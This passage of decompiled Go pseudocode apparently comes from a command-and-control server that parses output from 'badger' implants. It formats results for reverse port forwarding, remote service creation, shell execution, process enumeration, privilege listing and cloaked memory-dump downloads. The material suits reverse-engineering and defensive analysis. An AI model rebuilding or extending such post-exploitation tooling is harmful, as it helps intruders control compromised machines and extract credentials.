                        *(_QWORD *)v3295._0,
                        *(_QWORD *)(v3295._0 + 8LL),
                        unk_90EFF0,
                        1);
              v2910 = runtime.concatstring4(
                        0,
                        v2909._0,
                        v2909._1,
                        "[+] Ticket: ",
                        12,
                        *(_QWORD *)(v2321 + 16),
                        *(_QWORD *)(v2321 + 24),
                        &unk_84C015,
                        2);
              v1255 = (const char *)v2910._0;
              v1254 = v2910._1;
LABEL_1440:
              ii = v1955 + 1;
              v17 = v1254;
              k = v1255;
              cap = v2175;
              a2 = v1882;
            }
          default:
            goto LABEL_1032;
        }
      }
      switch ( ii )
      {
        case 53438LL:
          if ( a7 <= 1 )
            goto LABEL_1046;
          v943 = strings.Split(a6, a7, &unk_910A68, 1)._1;
          LODWORD(a2) = v943;
          if ( v943 < 2 )
            goto LABEL_1046;
          v3289 = strings.Split(v2396, v2398, &unk_910A68, 1);
          if ( v3289._1 == 0 )
            runtime.panicSliceB(1, 0);
          v2203 = (_QWORD *)v3289._0;
          v2742 = strings.Join(v3289._0 + (((1 - v944) >> 63) & 0x10uLL), v3289._1 - 1LL, v944 - 1, &unk_910A68, 1);
          v2357 = 0;
          v2358 = 0;
          v945 = runtime.convTstring(v2742._0, v2742._1);
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = v945;
          v946 = runtime.convTstring(*v2203, v2203[1]);
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = v946;
          v2354 = fmt.Sprintf("[*] Shell executed process [%s] => %s", 37, &v2357, 2, 2);
          runtime.deferreturn(v2354._0, v2354._1, v947, v948, v949, v950, v951, v952, v953);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        case 53747LL:
          if ( a7 == 0 )
            goto LABEL_1046;
          v3288 = strings.Split(a6, a7, &unk_910A68, 1);
          LODWORD(a2) = v3288._1;
          if ( v3288._1 == 2 && *(_QWORD *)(v3288._0 + 8LL) == 2 && **(_WORD **)v3288._0 == 17217 )
          {
            v1859 = *(_QWORD *)(v3288._0 + 24LL);
            v2139 = *(_QWORD *)(v3288._0 + 16LL);
            `sync.(*Mutex).Lock`(&stru_B898F8);
            v2743 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B590E0, v2139, v1859);
            v2072 = *(_QWORD *)v2743._0;
            v2331 = *(_QWORD *)(v2743._0 + 8LL);
            `sync.(*Mutex).Unlock`(&stru_B898F8);
            if ( v2743._1 != 0 )
              (*(void (__golang **)(__int64))(v2072 + 24))(v2331);
            v2744 = runtime.concatstring3(
                      0,
                      "Connection closed from client (rportfwd) [",
                      42,
                      v2139,
                      v1859,
                      &unk_90F030,
                      1);
            main.socks_telemetry_logger(v2744._0, v2744._1);
            goto LABEL_1046;
          }
          if ( v3288._1 == 3 && *(_QWORD *)(v3288._0 + 8LL) == 2 && **(_WORD **)v3288._0 == 16961 )
          {
            v1858 = *(_QWORD *)(v3288._0 + 24LL);
            v2138 = *(_QWORD *)(v3288._0 + 16LL);
            v1855 = *(_QWORD *)(v3288._0 + 40LL);
            v2135 = *(_QWORD *)(v3288._0 + 32LL);
            `sync.(*Mutex).Lock`(&stru_B898F8);
            v2745 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B590E0, v2138, v1858);
            v2071 = *(_QWORD *)v2745._0;
            v2330 = *(_QWORD *)(v2745._0 + 8LL);
            `sync.(*Mutex).Unlock`(&stru_B898F8);
            if ( v2745._1 != 0 )
            {
              v954 = 1;
            }
            else
            {
              time.Sleep(2000000000);
              `sync.(*Mutex).Lock`(&stru_B898F8);
              v2746 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B590E0, v2138, v1858);
              v2071 = *(_QWORD *)v2746._0;
              v2330 = *(_QWORD *)(v2746._0 + 8LL);
              `sync.(*Mutex).Unlock`(&stru_B898F8);
              v954 = v2746._1;
            }
            if ( v954 != 0 )
            {
              v3467 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v2135, v1855);
              LODWORD(a2) = v3467._1;
              LODWORD(ii) = v3467._2;
              LODWORD(a4) = v3467._3;
              if ( v3467._3 == 0 )
              {
                v1833 = v3467._2;
                v1832 = v3467._1;
                v2114 = v3467._0;
                `sync.(*Mutex).Lock`(&stru_B898F8);
                (*(void (__golang **)(__int64, __int64, __int64, __int64))(v2071 + 80))(v2330, v2114, v1832, v1833);
                `sync.(*Mutex).Unlock`(&stru_B898F8);
              }
            }
            else
            {
              v2747 = runtime.concatstring2(0, "sockettcp_send ", 15, v2138, v1858);
              main.parse_bgr_cmd(
                (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
                6,
                v2392,
                v2394,
                (const char *)v2747._0,
                v2747._1,
                (__int64)&unk_84C120,
                3,
                1);
              v2748 = runtime.concatstring3(
                        0,
                        "Connection closed from server (rportfwd) [",
                        42,
                        v2138,
                        v1858,
                        &unk_90F030,
                        1);
              main.socks_telemetry_logger(v2748._0, v2748._1);
            }
            goto LABEL_1046;
          }
          if ( v3288._1 == 4 && *(_QWORD *)(v3288._0 + 8LL) == 2 && **(_WORD **)v3288._0 == 16705 )
          {
            v955 = *(_QWORD *)(v3288._0 + 40LL);
            v956 = *(_QWORD *)(v3288._0 + 32LL);
            v957 = *(_QWORD *)(v3288._0 + 48LL);
            v958 = *(_QWORD *)(v3288._0 + 56LL);
            v1857 = *(_QWORD *)(v3288._0 + 24LL);
            v2137 = *(uint8 **)(v3288._0 + 16LL);
            v2749 = runtime.concatstring3(0, v956, v955, &unk_90EFD8, 1, v957, v958);
            v2134 = v2749._0;
            v1854 = v2749._1;
            v3469 = net.Dial(unk_84C189, 3, v2749._0, v2749._1);
            if ( v3469._2 != 0 )
            {
              v2413 = (*(_2__DWORDs (__golang **)(_QWORD, _QWORD))(v3469._2 + 24LL))(v3469._3, v3469._1);
              v2750 = runtime.concatstring5(
                        (unsigned int)&v2089,
                        (unsigned int)"Error connecting (rportfwd) ",
                        28,
                        v2134,
                        v1854,
                        (unsigned int)&unk_84C01F,
                        2,
                        v2413._0,
                        v2413._1,
                        (__int64)&unk_90EFE8,
                        1);
              main.socks_telemetry_logger(v2750._0, v2750._1);
              goto LABEL_1046;
            }
            v2329 = (uint8 *)v3469._1;
            str = (uint8 *)v3469._0;
            `sync.(*Mutex).Lock`(&stru_B898F8);
            v959 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string]net.Conn`, qword_B590E0, v2137, v1857);
            *v959 = str;
            if ( dword_B89DB0 != 0 )
            {
              v961 = runtime.gcWriteBarrier2();
              v960 = v2329;
              *v961 = v2329;
              v961[1] = v959[1];
            }
            else
            {
              v960 = v2329;
            }
            v959[1] = v960;
            `sync.(*Mutex).Unlock`(&stru_B898F8);
            v2410 = ($D89006630A0AA8517A72CBEFDAB1AB40 *)runtime.newobject(&RTYPE_$D89006630A0AA8517A72CBEFDAB1AB40);
            v2410->.F = (uintptr)main.process_badger_output.func16;
            v2410->.autotmp_603.len = v2394;
            if ( dword_B89DB0 != 0 )
              *runtime.gcWriteBarrier1() = v2392;
            v2410->.autotmp_603.str = (uint8 *)v2392;
            v2410->.autotmp_604.len = v1857;
            if ( dword_B89DB0 != 0 )
            {
              v963 = runtime.gcWriteBarrier1();
              v962 = v2137;
              *v963 = v2137;
            }
            else
            {
              v962 = v2137;
            }
            v2410->.autotmp_604.str = v962;
            v2410->.autotmp_605.tab = str;
            if ( dword_B89DB0 != 0 )
            {
              v965 = runtime.gcWriteBarrier1();
              v964 = v2329;
              *v965 = v2329;
            }
            else
            {
              v964 = v2329;
            }
            v2410->.autotmp_605.data = v964;
            runtime.newproc(v2410);
            v2357 = 0;
            v2358 = 0;
            v966 = runtime.convTstring(v2134, v1854);
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = v966;
            v967 = runtime.convTstring(v2137, v1857);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v967;
            v2354 = fmt.Sprintf("[*] Port forward => %s (%s)", 27, &v2357, 2, 2);
            runtime.deferreturn(v2354._0, v2354._1, v968, v969, v970, v971, v972, v973, v974);
            result._1 = v2354._1;
            result._0 = v2354._0;
          }
          else
          {
            if ( v3288._1 != 5 )
              goto LABEL_1046;
            ii = *(_QWORD *)(v3288._0 + 8LL);
            if ( ii != 2 )
              goto LABEL_1046;
            v2170 = (_QWORD *)v3288._0;
            if ( **(_WORD **)v3288._0 == 12593 )
            {
              `sync.(*Mutex).Lock`(&stru_B898F8);
              v2351 = runtime.makemap_small(v987);
              v2350 = runtime.convTstring(v2392, v2394);
              v988 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v2351, &unk_84C0FC, 3);
              *v988 = &RTYPE_string;
              if ( dword_B89DB0 != 0 )
              {
                v990 = runtime.gcWriteBarrier2();
                v989 = v2350;
                *v990 = (void *)v2350;
                v990[1] = (void *)v988[1];
              }
              else
              {
                v989 = v2350;
              }
              v988[1] = v989;
              v2752 = runtime.concatstring3(0, v2170[6], v2170[7], &unk_90EFD8, 1, v2170[8], v2170[9]);
              v2350 = runtime.convTstring(v2752._0, v2752._1);
              v991 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v2351, &unk_84C18C, 3);
              *v991 = &RTYPE_string;
              if ( dword_B89DB0 != 0 )
              {
                v993 = runtime.gcWriteBarrier2();
                v992 = v2350;
                *v993 = (void *)v2350;
                v993[1] = (void *)v991[1];
              }
              else
              {
                v992 = v2350;
              }
              v991[1] = v992;
              v2753 = runtime.concatstring3(0, v2170[2], v2170[3], &unk_90EFD8, 1, v2170[4], v2170[5]);
              v994 = (_QWORD *)runtime.mapassign_faststr(
                                 &`RTYPE_map[string]interface {}`,
                                 qword_B590E8,
                                 v2753._0,
                                 v2753._1);
              *v994 = &`RTYPE_map[string]interface {}`;
              if ( dword_B89DB0 != 0 )
              {
                v996 = runtime.gcWriteBarrier2();
                v995 = v2351;
                *v996 = (void *)v2351;
                v996[1] = (void *)v994[1];
              }
              else
              {
                v995 = v2351;
              }
              v994[1] = v995;
              `sync.(*Mutex).Unlock`(&stru_B898F8);
              v2363 = 0;
              v2364 = 0;
              v2365 = 0;
              v2366 = 0;
              v997 = runtime.convTstring(v2170[2], v2170[3]);
              *(_QWORD *)&v2363 = &RTYPE_string;
              *((_QWORD *)&v2363 + 1) = v997;
              v998 = runtime.convTstring(v2170[4], v2170[5]);
              *(_QWORD *)&v2364 = &RTYPE_string;
              *((_QWORD *)&v2364 + 1) = v998;
              v999 = runtime.convTstring(v2170[6], v2170[7]);
              *(_QWORD *)&v2365 = &RTYPE_string;
              *((_QWORD *)&v2365 + 1) = v999;
              v1000 = runtime.convTstring(v2170[8], v2170[9]);
              *(_QWORD *)&v2366 = &RTYPE_string;
              *((_QWORD *)&v2366 + 1) = v1000;
              v2754 = fmt.Sprintf("%s:%s => %s:%s", 14, &v2363, 4, 4);
              main.addToBadgerMeta((__int64)v2392, v2394, (__int64)"rportfwd(CHANGE)", 8, v2754._0, v2754._1);
              v2363 = 0;
              v2364 = 0;
              v2365 = 0;
              v2366 = 0;
              v1001 = runtime.convTstring(v2170[2], v2170[3]);
              *(_QWORD *)&v2363 = &RTYPE_string;
              *((_QWORD *)&v2363 + 1) = v1001;
              v1002 = runtime.convTstring(v2170[4], v2170[5]);
              *(_QWORD *)&v2364 = &RTYPE_string;
              *((_QWORD *)&v2364 + 1) = v1002;
              v1003 = runtime.convTstring(v2170[6], v2170[7]);
              *(_QWORD *)&v2365 = &RTYPE_string;
              *((_QWORD *)&v2365 + 1) = v1003;
              v1004 = runtime.convTstring(v2170[8], v2170[9]);
              *(_QWORD *)&v2366 = &RTYPE_string;
              *((_QWORD *)&v2366 + 1) = v1004;
              v2354 = fmt.Sprintf("[*] Started reverse port forwarding [%s:%s => %s:%s]", 52, &v2363, 4, 4);
              runtime.deferreturn(v2354._0, v2354._1, v1005, v1006, v1007, v1008, v1009, v1010, v1011);
              result._1 = v2354._1;
              result._0 = v2354._0;
            }
            else
            {
              if ( **(_WORD **)v3288._0 != 12849 )
                goto LABEL_1046;
              `sync.(*Mutex).Lock`(&stru_B898F8);
              v2751 = runtime.concatstring3(v2088, v2170[2], v2170[3], &unk_90EFD8, 1, v2170[4], v2170[5]);
              runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B590E8, v2751._0, v2751._1);
              `sync.(*Mutex).Unlock`(&stru_B898F8);
              `sync.(*Mutex).Lock`(&stru_B898E8);
              if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590C8, v2392, v2394)._1 != 0 )
              {
                v975 = (_QWORD *)runtime.mapaccess1_faststr(
                                   &`RTYPE_map[string]interface {}`,
                                   qword_B590C8,
                                   v2392,
                                   v2394);
                if ( (RTYPE *)*v975 != &`RTYPE_map[string]interface {}` )
                  runtime.panicdottypeE(*v975, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
                runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v975[1], "rportfwd(CHANGE)", 8);
              }
              `sync.(*Mutex).Unlock`(&stru_B898E8);
              runtime.newproc(off_8956B8);
              v2363 = 0;
              v2364 = 0;
              v2365 = 0;
              v2366 = 0;
              v976 = runtime.convTstring(v2170[2], v2170[3]);
              *(_QWORD *)&v2363 = &RTYPE_string;
              *((_QWORD *)&v2363 + 1) = v976;
              v977 = runtime.convTstring(v2170[4], v2170[5]);
              *(_QWORD *)&v2364 = &RTYPE_string;
              *((_QWORD *)&v2364 + 1) = v977;
              v978 = runtime.convTstring(v2170[6], v2170[7]);
              *(_QWORD *)&v2365 = &RTYPE_string;
              *((_QWORD *)&v2365 + 1) = v978;
              v979 = runtime.convTstring(v2170[8], v2170[9]);
              *(_QWORD *)&v2366 = &RTYPE_string;
              *((_QWORD *)&v2366 + 1) = v979;
              v2354 = fmt.Sprintf("[-] Stopped reverse port forwarding [%s:%s => %s:%s]", 52, &v2363, 4, 4);
              runtime.deferreturn(v2354._0, v2354._1, v980, v981, v982, v983, v984, v985, v986);
              result._1 = v2354._1;
              result._0 = v2354._0;
            }
          }
          return result;
        case 53987LL:
        case 54335LL:
          if ( a7 != 1 || *(_BYTE *)a6 != 63 )
            goto LABEL_1046;
          break;
        case 54193LL:
          if ( a7 > 1 )
          {
            v3287 = strings.Split(a6, a7, unk_90EFF0, 1);
            LODWORD(a2) = v3287._1;
            if ( (__int64)v3287._1 >= 2 && *(_QWORD *)(v3287._0 + 24LL) == 2 && **(_WORD **)(v3287._0 + 16LL) == 12593 )
            {
              v2354 = runtime.concatstring3(
                        0,
                        "[*] Created process in namespace: '",
                        35,
                        *(_QWORD *)v3287._0,
                        *(_QWORD *)(v3287._0 + 8LL),
                        &unk_910A60,
                        1);
              runtime.deferreturn(v2354._0, v2354._1, v1012, v1013, v1014, v1015, v1016, v1017, v1018);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
          }
          goto LABEL_1046;
        case 55355LL:
          v2354 = runtime.concatstring2(0, "[*] Hooked: 0x", 14, a6, a7);
          runtime.deferreturn(v2354._0, v2354._1, v1019, v1020, v1021, v1022, v1023, v1024, v1025);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        case 55719LL:
          v2354._0 = "[*] CoffExec Arguments Updated";
          v2354._1 = 30;
          runtime.deferreturn(
            (unsigned int)"[*] CoffExec Arguments Updated",
            a2,
            55719,
            a4,
            (_DWORD)k,
            a6,
            a7,
            (_DWORD)a8,
            a9);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        default:
          goto LABEL_1032;
      }
LABEL_1137:
      v2354._0 = "[-] Child process for fork and run is not configured";
      v2354._1 = 52;
      runtime.deferreturn(
        (unsigned int)"[-] Child process for fork and run is not configured",
        a2,
        ii,
        a4,
        (_DWORD)k,
        a6,
        1,
        (_DWORD)a8,
        a9);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    }
    if ( ii > 59265 )
    {
      switch ( ii )
      {
        case 59507LL:
          if ( a7 > 1 )
          {
            v3273 = strings.Split(a6, a7, unk_90EFF0, 1);
            cap = v3273._0;
            a2 = v3273._1;
            v1907 = v3273._1;
            v2212 = v3273._0;
            ii = 0;
            v17 = 29;
            k = "[*] Installed Applications:\n\n";
            while ( a2 > ii )
            {
              v1115 = ii;
              v1116 = 16 * ii;
              a7 = *(_QWORD *)(v1116 + cap + 8);
              a6 = *(_QWORD *)(v1116 + cap);
              if ( a7 > 1 )
              {
                v2086 = v1115;
                v2805 = runtime.concatstring4(0, k, v17, "  - ", 4, a6, a7, unk_90EFF0, 1);
                v1115 = v2086;
                v17 = v2805._1;
                k = (const char *)v2805._0;
                cap = v2212;
                a2 = v1907;
              }
              ii = v1115 + 1;
            }
            goto LABEL_1859;
          }
          goto LABEL_1046;
        case 59799LL:
          if ( a7 <= 1 )
            goto LABEL_1046;
          v3272 = strings.Split(a6, a7, &unk_910A68, 1);
          v1794 = v3272._0;
          v1795 = v3272._1;
          if ( (__int64)v3272._1 < 3 )
          {
            a2 = 0;
            v1744 = nullptr;
          }
          else
          {
            if ( *(_QWORD *)(v3272._0 + 8LL) == 2 )
            {
              if ( **(_WORD **)v3272._0 == 12593 )
              {
                v1898 = v3272._1;
                v2195 = v3272._0;
                v2357 = 0;
                v2358 = 0;
                v1045 = runtime.convTstring(*(_QWORD *)(v3272._0 + 16LL), *(_QWORD *)(v3272._0 + 24LL));
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = v1045;
                v1046 = runtime.convTstring(*(_QWORD *)(v2195 + 32), *(_QWORD *)(v2195 + 40));
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1046;
                v2758 = fmt.Sprintf("[+] Service '%s' created on host '%s'\n", 38, &v2357, 2, 2);
                v2759 = runtime.concatstring2(0, 0, 0, v2758._0, v2758._1);
                v1043 = v2759._1;
                v1044 = v2759._0;
                v1794 = v2195;
                v1795 = v1898;
              }
              else
              {
                v1043 = 0;
                v1044 = 0;
              }
            }
            else
            {
              v1043 = 0;
              v1044 = 0;
            }
            if ( v1795 >= 4 && *(_QWORD *)(v1794 + 56) == 2 && **(_WORD **)(v1794 + 48) == 12593 )
            {
              v2760 = runtime.concatstring2(0, v1044, v1043, "[+] Service started successfully", 32);
              v1744 = (const char *)v2760._0;
              a2 = v2760._1;
            }
            else
            {
              v2761 = runtime.concatstring2(0, v1044, v1043, "[-] Unable to start the service", 31);
              v1744 = (const char *)v2761._0;
              a2 = v2761._1;
            }
          }
          goto LABEL_1277;
        case 60130LL:
          v2354 = runtime.concatstring3(0, "[*] Imported powershell module of ", 34, a6, a7, " bytes", 6);
          runtime.deferreturn(v2354._0, v2354._1, v1047, v1048, v1049, v1050, v1051, v1052, v1053);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        case 60914LL:
          if ( a7 <= 1 )
            goto LABEL_1046;
          v3262 = strings.Split(a6, a7, &unk_910A68, 1);
          if ( (__int64)v3262._1 < 2 )
          {
            v2354._0 = "[-] Task not found";
            v2354._1 = 18;
            runtime.deferreturn(
              (unsigned int)"[-] Task not found",
              v3262._1,
              v1067,
              v1068,
              v1069,
              v1070,
              v1071,
              v1072,
              v1073);
          }
          else
          {
            v2354 = runtime.concatstring2(
                      0,
                      "[*] Stop Requested for Task-",
                      28,
                      *(_QWORD *)(v3262._0 + 16LL),
                      *(_QWORD *)(v3262._0 + 24LL));
            runtime.deferreturn(v2354._0, v2354._1, v1074, v1075, v1076, v1077, v1078, v1079, v1080);
          }
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        case 61861LL:
          if ( a7 > 1 )
          {
            if ( a7 == 2 && *(_WORD *)a6 == 16705 )
            {
              v2354._0 = "[+] Memory dump downloaded";
              v2354._1 = 26;
              runtime.deferreturn(
                (unsigned int)"[+] Memory dump downloaded",
                a2,
                61861,
                a4,
                (_DWORD)k,
                a6,
                2,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            v3260 = strings.Split(a6, a7, &unk_910A68, 1);
            LODWORD(a2) = v3260._1;
            if ( v3260._1 == 2 )
            {
              v2219 = v3260._0;
              v2772 = runtime.concatstring3(
                        0,
                        "[+] Captured process handle (PID: ",
                        34,
                        *(_QWORD *)v3260._0,
                        *(_QWORD *)(v3260._0 + 8LL),
                        &unk_84C013,
                        2);
              v2773 = runtime.concatstring2(0, v2772._0, v2772._1, "[+] Cloaking memory dump\n", 25);
              v2291 = v2773._0;
              v2039 = v2773._1;
              v2774 = strconv.Atoi(*(_QWORD *)(v2219 + 16), *(_QWORD *)(v2219 + 24));
              LODWORD(a2) = v2774._1;
              if ( v2774._1 == 0 )
              {
                v3261 = strconv.Itoa(v2774._0 / 1000000LL);
                v2775 = runtime.concatstring4(
                          0,
                          v2291,
                          v2039,
                          "[+] Memory dump size: ",
                          22,
                          v3261._0,
                          v3261._1,
                          " Mb\n",
                          4);
                v2354 = runtime.concatstring2(
                          0,
                          v2775._0,
                          v2775._1,
                          "[+] Downloading dump. This might take a while...\n",
                          49);
                runtime.deferreturn(v2354._0, v2354._1, v1081, v1082, v1083, v1084, v1085, v1086, v1087);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
            }
          }
          goto LABEL_1046;
        case 62424LL:
          if ( a7 <= 1 )
            goto LABEL_1046;
          *(_QWORD *)&v2363 = &RTYPE_string;
          *((_QWORD *)&v2363 + 1) = &sSessionId;
          *(_QWORD *)&v2364 = &RTYPE_string;
          *((_QWORD *)&v2364 + 1) = &off_9112B0;
          *(_QWORD *)&v2365 = &RTYPE_string;
          *((_QWORD *)&v2365 + 1) = &off_9118A0;
          *(_QWORD *)&v2366 = &RTYPE_string;
          *((_QWORD *)&v2366 + 1) = &off_9112C0;
          v2762 = fmt.Sprintf("%-12s | %-8s | %-35s | %s", 25, &v2363, 4, 4);
          v2763 = runtime.concatstring2(
                    0,
                    v2762._0,
                    v2762._1,
                    "\n=========================================================================\n",
                    75);
          v2119 = v2763._0;
          v1840 = v2763._1;
          v3269 = strings.Split(v2396, v2398, unk_90EFF0, 1);
          LODWORD(a2) = v3269._1;
          if ( v3269._1 == 0 )
            goto LABEL_1046;
          v1884 = (const char *)v3269._1;
          v1920 = ii;
          v2178 = v3269._0;
          v3270 = strings.Split(*(_QWORD *)v3269._0, *(_QWORD *)(v3269._0 + 8LL), &unk_910A68, 1);
          if ( v3270._1 == 2 )
          {
            v2246 = (_QWORD *)v3270._0;
            v2764 = runtime.concatstring4(
                      0,
                      0,
                      0,
                      "[*] Remote Process Enumeration For: '",
                      37,
                      *(_QWORD *)v3270._0,
                      *(_QWORD *)(v3270._0 + 8LL),
                      &unk_84C01B,
                      2);
            v2765 = runtime.concatstring5(
                      0,
                      v2764._0,
                      v2764._1,
                      (unsigned int)"[+] Process Count: ",
                      19,
                      v2246[2],
                      v2246[3],
                      (unsigned int)unk_90EFF0,
                      1,
                      v2119,
                      v1840);
            v1744 = (const char *)v2765._0;
            a2 = v2765._1;
            if ( v2246[3] == 1 )
            {
              a8 = (_BYTE *)v2246[2];
              if ( *a8 == 48 )
              {
                v2354 = runtime.concatstring3(0, "[-] No response from: '", 23, *v2246, v2246[1], &unk_910A60, 1);
                runtime.deferreturn(v2354._0, v2354._1, v1054, v1055, v1056, v1057, v1058, v1059, v1060);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
            }
          }
          else
          {
            a2 = 0;
            v1744 = nullptr;
          }
          v1061 = v2178 + (((1 - v1920) >> 63) & 0x10);
          v2178 = v1061;
          k = --v1884;
          ii = 0;
          while ( ii < (__int64)k )
          {
            v2014 = a2;
            v2266 = v1744;
            v1957 = ii;
            v3271 = strings.Split(*(_QWORD *)(16 * ii + v1061), *(_QWORD *)(16 * ii + v1061 + 8), &unk_84BFBA, 1);
            if ( (__int64)v3271._1 >= 4 )
            {
              v2158 = (_QWORD *)v3271._0;
              v2802 = strings.Join(v3271._0 + 48LL, v3271._1 - 3LL, v1110 - 3, &unk_84BFBA, 1);
              str = (uint8 *)v2802._0;
              v2086 = v2802._1;
              v2363 = 0;
              v2364 = 0;
              v2365 = 0;
              v2366 = 0;
              v1111 = runtime.convTstring(*v2158, v2158[1]);
              *(_QWORD *)&v2363 = &RTYPE_string;
              *((_QWORD *)&v2363 + 1) = v1111;
              v1112 = runtime.convTstring(v2158[2], v2158[3]);
              *(_QWORD *)&v2364 = &RTYPE_string;
              *((_QWORD *)&v2364 + 1) = v1112;
              v1113 = runtime.convTstring(v2158[4], v2158[5]);
              *(_QWORD *)&v2365 = &RTYPE_string;
              *((_QWORD *)&v2365 + 1) = v1113;
              v1114 = runtime.convTstring(str, v2086);
              *(_QWORD *)&v2366 = &RTYPE_string;
              *((_QWORD *)&v2366 + 1) = v1114;
              v2803 = fmt.Sprintf("%-12s | %-8s | %-35s | %s\n", 26, &v2363, 4, 4);
              v2804 = runtime.concatstring2(0, v2266, v2014, v2803._0, v2803._1);
              v1744 = (const char *)v2804._0;
              a2 = v2804._1;
            }
            else
            {
              a2 = v2014;
              v1744 = v2266;
            }
            ii = v1957 + 1;
            v1061 = v2178;
            k = v1884;
          }
          if ( a2 <= 1 )
            goto LABEL_1046;
          goto LABEL_1277;
        case 65103LL:
          if ( a7 <= 1 )
            goto LABEL_1046;
          v3263 = strings.Split(a6, a7, unk_90EFF0, 1);
          LODWORD(a2) = v3263._1;
          if ( (__int64)v3263._1 < 3 )
            goto LABEL_1046;
          v1916 = v3263._1;
          v2223 = v3263._0;
          v3264 = strings.Split(*(_QWORD *)v3263._0, *(_QWORD *)(v3263._0 + 8LL), &unk_910A68, 1);
          if ( (__int64)v3264._1 >= 3 )
          {
            v2101 = v3264._0;
            v2766 = runtime.concatstring4(
                      0,
                      "[*] Userinfo:\n\n",
                      15,
                      "[+] User: ",
                      10,
                      *(_QWORD *)v3264._0,
                      *(_QWORD *)(v3264._0 + 8LL),
                      unk_90EFF0,
                      1);
            v2767 = runtime.concatstring4(
                      0,
                      v2766._0,
                      v2766._1,
                      "[+] SID: ",
                      9,
                      *(_QWORD *)(v2101 + 16),
                      *(_QWORD *)(v2101 + 24),
                      unk_90EFF0,
                      1);
            if ( *(_QWORD *)(v2101 + 40) == 1 && **(_BYTE **)(v2101 + 32) == 48 )
            {
              v2768 = runtime.concatstring2(0, v2767._0, v2767._1, "[-] Elevated Privileges: False\n", 31);
              v1063 = (const char *)v2768._0;
              v1062 = v2768._1;
            }
            else
            {
              v2769 = runtime.concatstring2(0, v2767._0, v2767._1, "[+] Elevated Privileges: True\n", 30);
              v1063 = (const char *)v2769._0;
              v1062 = v2769._1;
            }
          }
          else
          {
            v1062 = 15;
            v1063 = "[*] Userinfo:\n\n";
          }
          v2295 = v1063;
          v2043 = v1062;
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &off_910F90;
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = &sPrivileges;
          v2770 = fmt.Sprintf("%-20s%s", 7, &v2357, 2, 2);
          v2771 = runtime.concatstring3(
                    0,
                    v2295,
                    v2043,
                    v2770._0,
                    v2770._1,
                    "\n====================================================\n",
                    54);
          v2295 = (const char *)v2771._0;
          v2043 = v2771._1;
          v3265 = strings.Split(*(_QWORD *)(v2223 + 16), *(_QWORD *)(v2223 + 24), &unk_84BFBA, 1);
          v1792 = v3265._0;
          v1793 = v3265._1;
          v1826 = v3265._1;
          v2107 = v3265._0;
          v1064 = 0;
          v1065 = v2043;
          v1066 = v2295;
          while ( 1 )
          {
            v2043 = v1065;
            v2295 = v1066;
            if ( v1793 <= v1064 )
              break;
            v1981 = v1064;
            v3268 = strings.Split(*(_QWORD *)(16 * v1064 + v1792), *(_QWORD *)(16 * v1064 + v1792 + 8), &unk_910A68, 1);
            if ( (__int64)v3268._1 < 3 )
            {
              if ( (__int64)v3268._1 < 2 )
              {
                v1090 = v2043;
                v1091 = v2295;
              }
              else if ( *(_QWORD *)(v3268._0 + 8LL) == 1 )
              {
                v1098 = *(_BYTE **)v3268._0;
                if ( **(_BYTE **)v3268._0 == 48 )
                {
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &off_910FB0;
                  v1101 = runtime.convTstring(*(_QWORD *)(v3268._0 + 16LL), *(_QWORD *)(v3268._0 + 24LL));
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1101;
                  v2789 = fmt.Sprintf("%-20s%s\n", 8, &v2357, 2, 2);
                  v2790 = runtime.concatstring2(0, v2295, v2043, v2789._0, v2789._1);
                  v1091 = (const char *)v2790._0;
                  v1090 = v2790._1;
                }
                else if ( *v1098 == 50 )
                {
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sEnabledAdjuste;
                  v1100 = runtime.convTstring(*(_QWORD *)(v3268._0 + 16LL), *(_QWORD *)(v3268._0 + 24LL));
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1100;
                  v2787 = fmt.Sprintf("%-20s%s\n", 8, &v2357, 2, 2);
                  v2788 = runtime.concatstring2(0, v2295, v2043, v2787._0, v2787._1);
                  v1091 = (const char *)v2788._0;
                  v1090 = v2788._1;
                }
                else if ( *v1098 == 51 )
                {
